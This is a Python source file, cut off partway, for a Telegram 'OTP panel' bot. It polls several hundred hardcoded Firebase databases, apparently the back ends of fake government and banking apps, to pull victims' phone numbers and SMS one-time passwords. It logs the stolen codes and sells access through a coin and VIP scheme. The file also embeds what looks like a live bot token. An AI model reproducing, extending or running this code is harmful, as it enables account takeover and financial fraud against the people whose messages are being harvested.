#!/usr/bin/env python3
"""
══════════════════════════════════════════════════════
  OTP PANEL BOT — PRIVATE ADMIN EDITION           
  Aggressive Number Extractor + Superfast Engine
══════════════════════════════════════════════════════
"""

import os
import re
import time
import json
import asyncio
import logging
from datetime import datetime
from typing import Optional
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup, KeyboardButton
from telegram.error import BadRequest
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

logging.basicConfig(
    format="%(asctime)s — %(name)s — %(levelname)s — %(message)s",
    level=logging.WARNING,
)

# ═══════════════════════════════════════════════════════
#  CONFIG & FOLDER STRUCTURE
# ═══════════════════════════════════════════════════════

RAW_URLS = [
    "https://aaaa-b3749-default-rtdb.firebaseio.com",
    "https://aashish-2e04c-default-rtdb.firebaseio.com",
    "https://aaya-6e335-default-rtdb.firebaseio.com",
    "https://aaya2-8df9a-default-rtdb.firebaseio.com",
    "https://access20-3fc38-default-rtdb.firebaseio.com",
    "https://activity-e16b3-default-rtdb.firebaseio.com",
    "https://admin-822e2-default-rtdb.firebaseio.com",
    "https://admin-panel-2272-default-rtdb.firebaseio.com",
    "https://ai-rto-9-default-rtdb.firebaseio.com",
    "https://airto-abde2-default-rtdb.firebaseio.com",
    "https://aiye-a-rajesh-default-rtdb.firebaseio.com",
    "https://ajay-33c1b-default-rtdb.firebaseio.com",
    "https://ajna-20fc4-default-rtdb.firebaseio.com",
    "https://alfabomber-c746b-default-rtdb.firebaseio.com",
    "https://alpha-af0d2.firebaseio.com",
    "https://amirrr-8a463-default-rtdb.firebaseio.com",
    "https://anamikaadminpanel-default-rtdb.firebaseio.com",
    "https://ankur-2511f-default-rtdb.firebaseio.com",
    "https://annapunna-12b79-default-rtdb.firebaseio.com",
    "https://anvith6-9450e-default-rtdb.firebaseio.com",
    "https://apkdriod-default-rtdb.firebaseio.com",
    "https://apkdriod-f6fb9-default-rtdb.firebaseio.com",
    "https://apkpure-6eb6a-default-rtdb.firebaseio.com",
    "https://app-2-7ac78-default-rtdb.firebaseio.com",
    "https://asdtest-project-default-rtdb.firebaseio.com",
    "https://aya-baby-c3a6b-default-rtdb.firebaseio.com",
    "https://aya-wed-anvith-default-rtdb.firebaseio.com",
    "https://babu-2b2c2-default-rtdb.firebaseio.com",
    "https://badboys-16296-default-rtdb.firebaseio.com",
    "https://bandhan2-7jan-default-rtdb.firebaseio.com",
    "https://bank-e-kyc-default-rtdb.firebaseio.com",
    "https://bihar-chandan-c2af8-default-rtdb.firebaseio.com",
    "https://bihar-new-770fb-default-rtdb.firebaseio.com",
    "https://biharnew-2380d-default-rtdb.firebaseio.com",
    "https://biharnew2-default-rtdb.firebaseio.com",
    "https://billojii-default-rtdb.firebaseio.com",
    "https://bittu-2d39e-default-rtdb.firebaseio.com",
    "https://bob-4-a4078-default-rtdb.firebaseio.com",
    "https://boi-3-8914d-default-rtdb.firebaseio.com",
    "https://bossuun-default-rtdb.firebaseio.com",
    "https://bu-3-13-default-rtdb.firebaseio.com",
    "https://business-apps-ba1-8d27c-default-rtdb.firebaseio.com",
    "https://business-apps-ba1-f86b7-default-rtdb.firebaseio.com",
    "https://can-4-668a0-default-rtdb.firebaseio.com",
    "https://challan5-default-rtdb.firebaseio.com",
    "https://chfjfj-c2857-default-rtdb.firebaseio.com",
    "https://chhnuk05-3188e-default-rtdb.firebaseio.com",
    "https://ck-kumar3-default-rtdb.firebaseio.com",
    "https://colana-84ce2-default-rtdb.firebaseio.com",
    "https://comeback-5b876-default-rtdb.firebaseio.com",
    "https://cs23-9e709-default-rtdb.firebaseio.com",
    "https://cs2xc-3951e-default-rtdb.firebaseio.com",
    "https://cs6mycarry68jh-default-rtdb.firebaseio.com",
    "https://csforme-dc64a-default-rtdb.firebaseio.com",
    "https://csk-41-default-rtdb.firebaseio.com",
    "https://cust-4-a7670-default-rtdb.firebaseio.com",
    "https://cust-6-default-rtdb.firebaseio.com",
    "https://customer03support-default-rtdb.firebaseio.com",
    "https://dark-274b4-default-rtdb.firebaseio.com",
    "https://darknet-26b68-default-rtdb.firebaseio.com",
    "https://davil-d4e77-default-rtdb.firebaseio.com",
    "https://demon-4-default-rtdb.firebaseio.com",
    "https://desi-742d2-default-rtdb.firebaseio.com",
    "https://desi-balak2-default-rtdb.firebaseio.com",
    "https://dev-rahul-3ca89-default-rtdb.firebaseio.com",
    "https://dhani-aa151-default-rtdb.firebaseio.com",
    "https://dhheee-b95dc-default-rtdb.firebaseio.com",
    "https://djjd-22e61-default-rtdb.firebaseio.com",
    "https://dogla-de225-default-rtdb.firebaseio.com",
    "https://doxci-9daa3-default-rtdb.firebaseio.com",
    "https://drugi-numer.firebaseio.com",
    "https://duuu-dc41d-default-rtdb.firebaseio.com",
    "https://dwala-3d1ff-default-rtdb.firebaseio.com",
    "https://dyydd-c53c8-default-rtdb.firebaseio.com",
    "https://e10ttqaq-default-rtdb.firebaseio.com",
    "https://e14turnament2-default-rtdb.firebaseio.com",
    "https://e5turnament2-default-rtdb.firebaseio.com",
    "https://egale-74-default-rtdb.firebaseio.com",
    "https://fir-1fa16-default-rtdb.firebaseio.com",
    "https://fir-27c9e-default-rtdb.firebaseio.com",
    "https://fir-408f9-default-rtdb.firebaseio.com",
    "https://fires-847da-default-rtdb.firebaseio.com",
    "https://flash-v7powerengine-v7-default-rtdb.firebaseio.com",
    "https://flashbomber-18413-default-rtdb.firebaseio.com",
    "https://fortydata-fee65-default-rtdb.firebaseio.com",
    "https://fpro3indus-default-rtdb.firebaseio.com",
    "https://gaandkiaand-default-rtdb.firebaseio.com",
    "https://gas56-5d2b9-default-rtdb.firebaseio.com",
    "https://gggggg-979bd-default-rtdb.firebaseio.com",
    "https://gghhh-35b79-default-rtdb.firebaseio.com",
    "https://giagas2-default-rtdb.firebaseio.com",
    "https://gjhghjj-3d251-default-rtdb.firebaseio.com",
    "https://go-one-1b6b2-default-rtdb.firebaseio.com",
    "https://gren-ff2af-default-rtdb.firebaseio.com",
    "https://h-5-12-default-rtdb.firebaseio.com",
    "https://hch-cj-default-rtdb.firebaseio.com",
    "https://hdhe-4dad5-default-rtdb.firebaseio.com",
    "https://hdjdjdj-a73f2-default-rtdb.firebaseio.com",
    "https://hdmax1-58366-default-rtdb.firebaseio.com",
    "https://hehe-679dd-default-rtdb.firebaseio.com",
    "https://hello-6153b-default-rtdb.firebaseio.com",
    "https://hopkhfg-9981a-default-rtdb.firebaseio.com",
    "https://hospital-8707c-default-rtdb.firebaseio.com",
    "https://hsm2pro21-default-rtdb.firebaseio.com",
    "https://igii-1d529-default-rtdb.firebaseio.com",
    "https://imdum-6e873-default-rtdb.firebaseio.com",
    "https://indus-1-cec4f-default-rtdb.firebaseio.com",
    "https://inf-flash-default-rtdb.firebaseio.com",
    "https://jaduopop-a9a12-default-rtdb.firebaseio.com",
    "https://jamtar7-95f77-default-rtdb.firebaseio.com",
    "https://jamtara118-7cd20-default-rtdb.firebaseio.com",
    "https://jamtara123-42608-default-rtdb.firebaseio.com",
    "https://jamtara133-61d7e-default-rtdb.firebaseio.com",
    "https://jamtara140-73bf7-default-rtdb.firebaseio.com",
    "https://jamtara150-62b22-default-rtdb.firebaseio.com",
    "https://jamtara181-default-rtdb.firebaseio.com",
    "https://jamtara32-4a5f1-default-rtdb.firebaseio.com",
    "https://jamtara74-c231e-default-rtdb.firebaseio.com",
    "https://jayma-9ce22-default-rtdb.firebaseio.com",
    "https://jeet-op-default-rtdb.firebaseio.com",
    "https://jjkkkk-a6cad-default-rtdb.firebaseio.com",
    "https://jsjsjs-20d84-default-rtdb.firebaseio.com",
    "https://juhiishita786-67829-default-rtdb.firebaseio.com",
    "https://kanha-3bf53-default-rtdb.firebaseio.com",
    "https://karishmacsc-42128-default-rtdb.firebaseio.com",
    "https://kha-hai-default-rtdb.firebaseio.com",
    "https://kingbggbb-default-rtdb.firebaseio.com",
    "https://kisi-d6da8-default-rtdb.firebaseio.com",
    "https://kitter-34345-default-rtdb.firebaseio.com",
    "https://kitter-rajk8-default-rtdb.firebaseio.com",
    "https://kituu36-58290-default-rtdb.firebaseio.com",
    "https://komaljah-default-rtdb.firebaseio.com",
    "https://kumarlive1-default-rtdb.firebaseio.com",
    "https://kumu-f2257-default-rtdb.firebaseio.com",
    "https://lalanashish2-default-rtdb.firebaseio.com",
    "https://lalannew-9392c-default-rtdb.firebaseio.com",
    "https://lalannew5-default-rtdb.firebaseio.com",
    "https://lalansale-default-rtdb.firebaseio.com",
    "https://lalit-7b538-default-rtdb.firebaseio.com",
    "https://lawrence-7b55f-default-rtdb.firebaseio.com",
    "https://le-bhaii-default-rtdb.firebaseio.com",
    "https://loda-5029e-default-rtdb.firebaseio.com",
    "https://loda-9358c-default-rtdb.firebaseio.com",
    "https://lovefimus-default-rtdb.firebaseio.com",
    "https://maik-31440-default-rtdb.firebaseio.com",
    "https://mano99-default-rtdb.firebaseio.com",
    "https://manuwa-bb70a-default-rtdb.firebaseio.com",
    "https://maxa29-f652e-default-rtdb.firebaseio.com",
    "https://mayor-6f08c-default-rtdb.firebaseio.com",
    "https://mera-wala-71a5e-default-rtdb.firebaseio.com",
    "https://mera5-a7138-default-rtdb.firebaseio.com",
    "https://mithun-3d803-default-rtdb.firebaseio.com",
    "https://mman-433ae-default-rtdb.firebaseio.com",
    "https://mmmm-f7678-default-rtdb.firebaseio.com",
    "https://money-ace2c-default-rtdb.firebaseio.com",
    "https://mp-24jfg-default-rtdb.firebaseio.com",
    "https://mpari-6a6e5-default-rtdb.firebaseio.com",
    "https://muajob-29c86-default-rtdb.firebaseio.com",
    "https://mun4-ff5d4-default-rtdb.firebaseio.com",
    "https://myabtar-default-rtdb.firebaseio.com",
    "https://myadmin-38635-default-rtdb.firebaseio.com",
    "https://myapp-8228a-default-rtdb.firebaseio.com",
    "https://mypanelbot-default-rtdb.firebaseio.com",
    "https://navin512-54d6f-default-rtdb.firebaseio.com",
    "https://newappi-7661a-default-rtdb.firebaseio.com",
    "https://newspreding-default-rtdb.firebaseio.com",
    "https://nky0-a5870-default-rtdb.firebaseio.com",
    "https://nn02-7189f-default-rtdb.firebaseio.com",
    "https://paid-hack-2-default-rtdb.firebaseio.com",
    "https://paidhackrat-default-rtdb.firebaseio.com",
    "https://pand-c8e35-default-rtdb.firebaseio.com",
    "https://panel-wala-v108-default-rtdb.firebaseio.com",
    "https://panel-wala-v11-default-rtdb.firebaseio.com",
    "https://panel-wala-v16-default-rtdb.firebaseio.com",
    "https://panel-wala-v17-default-rtdb.firebaseio.com",
    "https://panel-wala-v28-default-rtdb.firebaseio.com",
    "https://panel-wala-v40-default-rtdb.firebaseio.com",
    "https://panel-wala-v64-default-rtdb.firebaseio.com",
    "https://panel-wala-v70-default-rtdb.firebaseio.com",
    "https://panel123628-default-rtdb.firebaseio.com",
    "https://parkashbhai-default-rtdb.firebaseio.com",
    "https://pawankumar92342038-8f702-default-rtdb.firebaseio.com",
    "https://pawanpanel-63418-default-rtdb.firebaseio.com",
    "https://pehla-panel-green-default-rtdb.firebaseio.com",
    "https://pinkyrani-default-rtdb.firebaseio.com",
    "https://pintu-8921f-default-rtdb.firebaseio.com",
    "https://pk114-6e828-default-rtdb.firebaseio.com",
    "https://pk175-b429e-default-rtdb.firebaseio.com",
    "https://please-2b091-default-rtdb.firebaseio.com",
    "https://pm-india-07bhb-default-rtdb.firebaseio.com",
    "https://pm-india-07y-gu-default-rtdb.firebaseio.com",
    "https://pm-kisan-01hfg-default-rtdb.firebaseio.com",
    "https://pm-kisan-03-9c8f7-default-rtdb.firebaseio.com",
    "https://pm-kisan-04-de0e4-default-rtdb.firebaseio.com",
    "https://pm-kisan-05jg-default-rtdb.firebaseio.com",
    "https://pm-kisan-111-default-rtdb.firebaseio.com",
    "https://pm-kisan-13bguh-default-rtdb.firebaseio.com",
    "https://pm-kisan-13gfh-default-rtdb.firebaseio.com",
    "https://pm-kisan-17hh-default-rtdb.firebaseio.com",
    "https://pm-kisan-18hgu-default-rtdb.firebaseio.com",
    "https://pm-kisan-20-vgg-default-rtdb.firebaseio.com",
    "https://pm-kisan-21gvh-default-rtdb.firebaseio.com",
    "https://pm-kisan-24dty-59dd1-default-rtdb.firebaseio.com",
    "https://pm-kisan-25hxg-default-rtdb.firebaseio.com",
    "https://pm-kisan-28hhj-default-rtdb.firebaseio.com",
    "https://pm-kisan-28jbj-default-rtdb.firebaseio.com",
    "https://pm-kisan-28ugg-default-rtdb.firebaseio.com",
    "https://pm-kishan-23gug-default-rtdb.firebaseio.com",
    "https://pm-kishan-24hguh-default-rtdb.firebaseio.com",
    "https://pm-kishan-24jfyg-default-rtdb.firebaseio.com",
    "https://pm-kishan-28bub-default-rtdb.firebaseio.com",
    "https://pm-kishan-30-huhj-default-rtdb.firebaseio.com",
    "https://pm-kishan-31-ea1ac-default-rtdb.firebaseio.com",
    "https://pm-kishan-a8-default-rtdb.firebaseio.com",
    "https://pm-kishan-b3-default-rtdb.firebaseio.com",
    "https://pm-kishan-b4-default-rtdb.firebaseio.com",
    "https://pm-modi-22dh-default-rtdb.firebaseio.com",
    "https://pm-modi-22hch-hu-default-rtdb.firebaseio.com",
    "https://pm-modi-27jff-default-rtdb.firebaseio.com",
    "https://pmfg-ccccc-default-rtdb.firebaseio.com",
    "https://pmkisan-9fdd5-default-rtdb.firebaseio.com",
    "https://pmnr1newad-default-rtdb.firebaseio.com",
    "https://pmsjdj-default-rtdb.firebaseio.com",
    "https://pohn-cd7ea-default-rtdb.firebaseio.com",
    "https://pojakr-d81e3-default-rtdb.firebaseio.com",
    "https://pp30-fc7e5-default-rtdb.firebaseio.com",
    "https://privatesok-59944-default-rtdb.firebaseio.com",
    "https://priyaknn-3e914-default-rtdb.firebaseio.com",
    "https://proffercelawte-default-rtdb.firebaseio.com",
    "https://project-f2fd6-default-rtdb.firebaseio.com",
    "https://project0809-c3674-default-rtdb.firebaseio.com",
    "https://project3-13fff-default-rtdb.firebaseio.com",
    "https://projectpksk05102025-default-rtdb.firebaseio.com",
    "https://projectpm0809-default-rtdb.firebaseio.com",
    "https://projectpm2209-default-rtdb.firebaseio.com",
    "https://projectrto2209-default-rtdb.firebaseio.com",
    "https://projectsb0810-default-rtdb.firebaseio.com",
    "https://pung-345e5-default-rtdb.firebaseio.com",
    "https://pvn7-a873a-default-rtdb.firebaseio.com",
    "https://r62710898-39a8e-default-rtdb.firebaseio.com",
    "https://radhe-d31aa-default-rtdb.firebaseio.com",
    "https://raghu-c1d6f-default-rtdb.firebaseio.com",
    "https://rahg-4564c-default-rtdb.firebaseio.com",
    "https://rahu80759-ac69b-default-rtdb.firebaseio.com",
    "https://rahul-54fe9-default-rtdb.firebaseio.com",
    "https://rahul-6bf55-default-rtdb.firebaseio.com",
    "https://rahulcscperosnl-default-rtdb.firebaseio.com",
    "https://rahulgandhi-d09ca-default-rtdb.firebaseio.com",
    "https://raj-kumar-63492-default-rtdb.firebaseio.com",
    "https://raj254346kumar-84033-default-rtdb.firebaseio.com",
    "https://raja252525raj-4ee9a-default-rtdb.firebaseio.com",
    "https://rajputchuttad-default-rtdb.firebaseio.com",
    "https://rajputlodu-5bed0-default-rtdb.firebaseio.com",
    "https://rajshoott-adminna-kutt-default-rtdb.firebaseio.com",
    "https://rajucs-bca5d-default-rtdb.firebaseio.com",
    "https://raki143aa-default-rtdb.firebaseio.com",
    "https://rameshwar-7okt-default-rtdb.firebaseio.com",
    "https://randa-2609c-default-rtdb.firebaseio.com",
    "https://randi-rona-81876-default-rtdb.firebaseio.com",
    "https://rando-acf5a-default-rtdb.firebaseio.com",
    "https://ranjibses-default-rtdb.firebaseio.com",
    "https://rantaishita-f7614-default-rtdb.firebaseio.com",
    "https://ravi-23776-default-rtdb.firebaseio.com",
    "https://raxtyc-default-rtdb.firebaseio.com",
    "https://rbl-7-e796b-default-rtdb.firebaseio.com",
    "https://rc-39-15-default-rtdb.firebaseio.com",
    "https://rdkkk-a6706-default-rtdb.firebaseio.com",
    "https://rexxx-4c7a7-default-rtdb.firebaseio.com",
    "https://rider-a922c-default-rtdb.firebaseio.com",
    "https://risho-d4c66-default-rtdb.firebaseio.com",
    "https://rmx3511uuj-default-rtdb.firebaseio.com",
    "https://rnd12-17508-default-rtdb.firebaseio.com",
    "https://rontem-a082b-default-rtdb.firebaseio.com",
    "https://root-3rto-default-rtdb.firebaseio.com",
    "https://rt51-6e1df-default-rtdb.firebaseio.com",
    "https://rto-10-default-rtdb.firebaseio.com",
    "https://rto-47-b39f4-default-rtdb.firebaseio.com",
    "https://rto-chalan-14-gyf-default-rtdb.firebaseio.com",
    "https://rto-chalan-b10ad-default-rtdb.firebaseio.com",
    "https://rto-e-chall-4-default-rtdb.firebaseio.com",
    "https://rto23-a5d99-default-rtdb.firebaseio.com",
    "https://rto50-84d38-default-rtdb.firebaseio.com",
    "https://rto68-1a61f-default-rtdb.firebaseio.com",
    "https://rto9-d2b33-default-rtdb.firebaseio.com",
    "https://rto91-2b27f-default-rtdb.firebaseio.com",
    "https://rtoadmin-49319-default-rtdb.firebaseio.com",
    "https://rtochallan-8579d-default-rtdb.firebaseio.com",
    "https://rtochallan8-default-rtdb.firebaseio.com",
    "https://rtomatrix-c1e78-default-rtdb.firebaseio.com",
    "https://rtompari-default-rtdb.firebaseio.com",
    "https://ruff-panel-default-rtdb.firebaseio.com",
    "https://runjun-master-panel-default-rtdb.firebaseio.com",
    "https://ruparamee-14f4b-default-rtdb.firebaseio.com",
    "https://s85138920-87594-default-rtdb.firebaseio.com",
    "https://salasali6990-1171d-default-rtdb.firebaseio.com",
    "https://samar84900-6f084-default-rtdb.firebaseio.com",
    "https://samar95476-54eb9-default-rtdb.firebaseio.com",
    "https://sampanel-fc525-default-rtdb.firebaseio.com",
    "https://sanj-683c4-default-rtdb.firebaseio.com",
    "https://sanjee-9918a-default-rtdb.firebaseio.com",
    "https://santosh-jii-default-rtdb.firebaseio.com",
    "https://sb35-d1851-default-rtdb.firebaseio.com",
    "https://sbi-credit-card-27-default-rtdb.firebaseio.com",
    "https://sbi-yono-i31an-default-rtdb.firebaseio.com",
    "https://sep12-aea6d-default-rtdb.firebaseio.com",
    "https://server-1-c3501-default-rtdb.firebaseio.com",
    "https://server-2-a095f-default-rtdb.firebaseio.com",
    "https://server-2-fb768-default-rtdb.firebaseio.com",
    "https://server-23-d1605-default-rtdb.firebaseio.com",
    "https://server-3-e44be-default-rtdb.firebaseio.com",
    "https://server-6-42c3b-default-rtdb.firebaseio.com",
    "https://server-97e23-default-rtdb.firebaseio.com",
    "https://server14-c6551-default-rtdb.firebaseio.com",
    "https://sexology-6fa9c-default-rtdb.firebaseio.com",
    "https://sexy-chat-c66b8-default-rtdb.firebaseio.com",
    "https://shooot-admin-kitter-default-rtdb.firebaseio.com",
    "https://shoot44-default-rtdb.firebaseio.com",
    "https://sikapro13uagtwo-default-rtdb.firebaseio.com",
    "https://singhaana-6f199-default-rtdb.firebaseio.com",
    "https://sirelech1-default-rtdb.firebaseio.com",
    "https://skkumar-2cb0e-default-rtdb.firebaseio.com",
    "https://smas-8bff8-default-rtdb.firebaseio.com",
    "https://sms-receive-22100.firebaseio.com",
    "https://smsmms-3b08e-default-rtdb.firebaseio.com",
    "https://spy-25-default-rtdb.firebaseio.com",
    "https://strom-90e84-default-rtdb.firebaseio.com",
    "https://stsfk30aug-default-rtdb.firebaseio.com",
    "https://suraj-30e07-default-rtdb.firebaseio.com",
    "https://suraj-b9a86-default-rtdb.firebaseio.com",
    "https://svi13-531bf-default-rtdb.firebaseio.com",
    "https://testing-81627-default-rtdb.firebaseio.com",
    "https://testingyou-2dcac-default-rtdb.firebaseio.com",
    "https://tillu-2-default-rtdb.firebaseio.com",
    "https://tryagainnew-58f1a-default-rtdb.firebaseio.com",
    "https://trying-90b4b-default-rtdb.firebaseio.com",
    "https://trypan3l-default-rtdb.firebaseio.com",
    "https://tt01-5e373-default-rtdb.firebaseio.com",
    "https://u13667713-dc566-default-rtdb.firebaseio.com",
    "https://u16714964-283ef-default-rtdb.firebaseio.com",
    "https://u24143844-c1b11-default-rtdb.firebaseio.com",
    "https://u24153206-5eef6-default-rtdb.firebaseio.com",
    "https://u2519579-a31aa-default-rtdb.firebaseio.com",
    "https://u25428732-91bd9-default-rtdb.firebaseio.com",
    "https://u25783858-e6739-default-rtdb.firebaseio.com",
    "https://u2865726-eeb1f-default-rtdb.firebaseio.com",
    "https://u40179853-987df-default-rtdb.firebaseio.com",
    "https://u58325342-dffc0-default-rtdb.firebaseio.com",
    "https://u62751482-f5b46-default-rtdb.firebaseio.com",
    "https://u62803313-e54bc-default-rtdb.firebaseio.com",
    "https://u66grdgh-default-rtdb.firebaseio.com",
    "https://u67583339-bf0c1-default-rtdb.firebaseio.com",
    "https://u72328193-47b68-default-rtdb.firebaseio.com",
    "https://u72749819-fa563-default-rtdb.firebaseio.com",
    "https://u75887828-b5a63-default-rtdb.firebaseio.com",
    "https://u8208372-ad1d1-default-rtdb.firebaseio.com",
    "https://udkudjudj-default-rtdb.firebaseio.com",
    "https://ufff-52c18-default-rtdb.firebaseio.com",
    "https://ujjwal-86c6e-default-rtdb.firebaseio.com",
    "https://ullusah-default-rtdb.firebaseio.com",
    "https://ultra-14-default-rtdb.firebaseio.com",
    "https://ultra29s25ultra-4ef28-default-rtdb.firebaseio.com",
    "https://ultra381144-d1af5-default-rtdb.firebaseio.com",
    "https://vdgdgd-80f1e-default-rtdb.firebaseio.com",
    "https://vecna-82db2-default-rtdb.firebaseio.com",
    "https://vgfffd-bef01-default-rtdb.firebaseio.com",
    "https://vibe-d238e-default-rtdb.firebaseio.com",
    "https://videocalls-f3434-default-rtdb.firebaseio.com",
    "https://virugoniya-default-rtdb.firebaseio.com",
    "https://vishnunew16-default-rtdb.firebaseio.com",
    "https://vsbsvs-default-rtdb.firebaseio.com",
    "https://xc04-52348-default-rtdb.firebaseio.com",
    "https://yes2-ead3d-default-rtdb.firebaseio.com",
    "https://yono-sb41-default-rtdb.firebaseio.com"
]

DATABASES = {f"P_{i}": url for i, url in enumerate(RAW_URLS)}

POLL_INTERVAL   = 3  # MAX SPEED  
SMS_LIMIT       = 20       
TOKEN           = "8740541297:AAHel6_iP7V31RjThL2rv5N4VKIqenKuOHU"
BOT_USERNAME    = "jdfhjdfdbot"

ADMIN_IDS: set[int] = {
    6860106371,   
}

DB_DIR = "Panel_Databases"
USERS_DIR = os.path.join(DB_DIR, "Users")
CLONES_DIR = os.path.join(DB_DIR, "Clones")
SYS_DIR = os.path.join(DB_DIR, "System")
SMS_LOG_FILE = os.path.join(SYS_DIR, "Super_Admin_SMS_Log.txt")

# ═══════════════════════════════════════════════════════
#  GLOBAL STATE & HIGH-SPEED CACHE
# ═══════════════════════════════════════════════════════

seen_ids:  set[str] = set()   
first_run: bool     = True
_main_app: Optional[Application] = None
_http_session: Optional[aiohttp.ClientSession] = None
start_time = time.time()
total_otps_processed = 0

all_users: dict[int, dict] = {}
pending_action: dict[int, dict] = {}
user_cooldowns: dict[int, float] = {}
user_focus: dict[str, dict[int, str]] = {TOKEN: {}}  
chats_registry: dict[str, set[int]] = {TOKEN: set()} 

CLONES: dict[str, dict] = {}
GLOBAL_DEVICE_CACHE: dict[str, list] = {}

SETTINGS = {
    "base_price": 30,
    "global_panels": []
}

# ═══════════════════════════════════════════════════════
#  INDIVIDUAL FILE DATA SYSTEM (CRASH PROOF)
# ═══════════════════════════════════════════════════════

def init_dirs():
    os.makedirs(USERS_DIR, exist_ok=True)
    os.makedirs(CLONES_DIR, exist_ok=True)
    os.makedirs(SYS_DIR, exist_ok=True)
    if not os.path.exists(SMS_LOG_FILE):
        with open(SMS_LOG_FILE, "w", encoding="utf-8") as f:
            f.write("--- SYSTEM MASTER SMS LOG ---\n")

def load_data():
    global all_users, CLONES, SETTINGS
    init_dirs()
    
    set_path = os.path.join(SYS_DIR, "settings.json")
    if os.path.exists(set_path):
        try:
            with open(set_path, "r", encoding="utf-8") as f:
                SETTINGS.update(json.load(f))
        except: pass

    for fname in os.listdir(USERS_DIR):
        if fname.endswith(".json"):
            try:
                uid = int(fname.split(".")[0])
                with open(os.path.join(USERS_DIR, fname), "r", encoding="utf-8") as f:
                    all_users[uid] = json.load(f)
            except: pass
                
    for fname in os.listdir(CLONES_DIR):
        if fname.endswith(".json"):
            try:
                with open(os.path.join(CLONES_DIR, fname), "r", encoding="utf-8") as f:
                    cdata = json.load(f)
                    restored_users = {int(k): v for k, v in cdata.get("users", {}).items()}
                    cdata["users"] = restored_users
                    token = cdata.get("bot_token")
                    if token:
                        CLONES[token] = cdata
            except: pass
            
    for adm in ADMIN_IDS:
        if adm in all_users:
            all_users[adm]["global_spam"] = True # Force ON automatically
            save_user(adm)
        if adm not in all_users:
            all_users[adm] = {
                "name": "Supreme Owner",
                "username": "",
                "joined_at": datetime.now().strftime("%d %b %Y %I:%M %p"),
                "verified": True,
                "referrals": 0,
                "coins": 999999,
                "vip_until": 2e10,
                "vip_paused_left": 0.0,
                "vip_expired_purchases": 0,
                "bot_expired_purchases": 0,
                "pdb_expired_purchases": 0,
                "otp_count": 0,
                "bots_created": 0,
                "bonus_10_received": True,
                "global_spam": True, # Active by default
                "custom_dbs": [],
                "selected_panel": "ALL",
                "transactions": [],
                "referred_by": None,
                "banned": False
            }
            save_user(adm)

def save_user(uid: int):
    init_dirs()
    if uid in all_users:
        with open(os.path.join(USERS_DIR, f"{uid}.json"), "w", encoding="utf-8") as f:
            json.dump(all_users[uid], f, indent=4)

def save_clone(token: str):
    init_dirs()
    if token in CLONES:
        safe_name = token.replace(":", "_")
        data = CLONES[token].copy()
        data["bot_token"] = token 
        data.pop("app", None) 
        with open(os.path.join(CLONES_DIR, f"{safe_name}.json"), "w", encoding="utf-8") as f:
            json.dump(data, f, indent=4)

def save_settings():
    init_dirs()
    with open(os.path.join(SYS_DIR, "settings.json"), "w", encoding="utf-8") as f:
        json.dump(SETTINGS, f, indent=4)

def _sync_save_data():
    save_settings()
    for uid in list(all_users.keys()):
        save_user(uid)
    for token in list(CLONES.keys()):
        save_clone(token)

async def save_data_async():
    await asyncio.to_thread(_sync_save_data)

def master_log_sms(number: str, message: str, otp: str):
    try:
        t = datetime.now().strftime("%d-%b-%Y %I:%M:%S %p")
        log_line = f"[{t}] NUM: {number} | OTP: {otp or 'N/A'} | MSG: {message}\n"
        with open(SMS_LOG_FILE, "a", encoding="utf-8") as f:
            f.write(log_line)
    except: pass

async def auto_save_loop():
    while True:
        await asyncio.sleep(60)
        await save_data_async()

# ═══════════════════════════════════════════════════════
#  ANTI-SPAM & UTILS
# ═══════════════════════════════════════════════════════

def get_user_dbs(uinfo: dict) -> list:
    dbs = uinfo.get("custom_dbs", [])
    valid_urls = []
    now = time.time()
    for db in dbs:
        if isinstance(db, str): 
            valid_urls.append(db)
        elif isinstance(db, dict) and db.get("expiry", 0) > now:
            valid_urls.append(db["url"])
            
    if isinstance(uinfo.get("custom_db"), str) and uinfo["custom_db"] not in valid_urls:
        valid_urls.append(uinfo["custom_db"])
        
    return list(set(valid_urls))

def is_spamming(user_id: int) -> bool:
    if user_id in ADMIN_IDS: return False
    now = time.time()
    last_click = user_cooldowns.get(user_id, 0)
    if now - last_click < 1.0:  
        return True
    user_cooldowns[user_id] = now
    return False

def tlog(msg: str) -> None:
    t = datetime.now().strftime("%I:%M:%S %p")
    print(f"[{t}]  {msg}", flush=True)

async def global_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    err_str = str(context.error)
    if any(e in err_str for e in ["Forbidden", "Chat not found", "bot was blocked", "not modified", "Message to edit not found", "ChatNotFound"]):
        return
    if re.match(r"^-?\d+$", err_str.strip()): return
    tlog(f"Telegram API Error: {err_str}")

# ═══════════════════════════════════════════════════════
#  FAST HTTP SESSION MANAGER (TIMEOUT 3 SECONDS)
# ═══════════════════════════════════════════════════════

async def get_http_session() -> aiohttp.ClientSession:
    global _http_session
    if _http_session is None or _http_session.closed:
        connector = aiohttp.TCPConnector(limit=1000, keepalive_timeout=30)
        _http_session = aiohttp.ClientSession(connector=connector)
    return _http_session

async def fb_get(path: str, base: str) -> Optional[dict]:
    try:
        session = await get_http_session()
        url = f"{base}/{path}.json" if path else f"{base}/.json?shallow=true"
        if not path: url = url.replace("?shallow=true", ".json")
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=3)) as r:
            if r.status != 200: return None
            data = await r.json(content_type=None)
            return data if isinstance(data, dict) else None
    except Exception: return None

async def fb_keys(path: str, base: str) -> list[str]:
    try:
        session = await get_http_session()
        url = f"{base}/{path}.json?shallow=true" if path else f"{base}/.json?shallow=true"
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=3)) as r:
            if r.status != 200: return []
            data = await r.json(content_type=None)
            return list(data.keys()) if isinstance(data, dict) else []
    except Exception: return []

# ═══════════════════════════════════════════════════════
#  UTILITY FUNCTIONS
# ═══════════════════════════════════════════════════════

def fmt_num(n: str) -> str:
    c = re.sub(r"\D", "", str(n))
    if c.startswith("91") and len(c) == 12: return f"+{c}"
    if len(c) == 10: return f"+91{c}"
    if len(c) > 4: return f"+{c}"
    return c

def extract_all_nums(*dicts) -> list[str]:
    nums = []
    keys_to_check = ["sim1Number", "sim2Number", "numberSim1", "numberSim2", "mobNo", "phoneNumber", "phone", "sim1", "sim2", "mobile"]
    for d in dicts:
        if not isinstance(d, dict): continue
        for k in keys_to_check:
            val = str(d.get(k, ""))
            if val and len(re.sub(r"\D", "", val)) > 4:
                nums.append(fmt_num(val))
    return list(set(nums))

def bat_emoji(pct: int) -> str:
    return "🔋" if pct >= 20 else "🪫"

OTP_PATTERNS = [
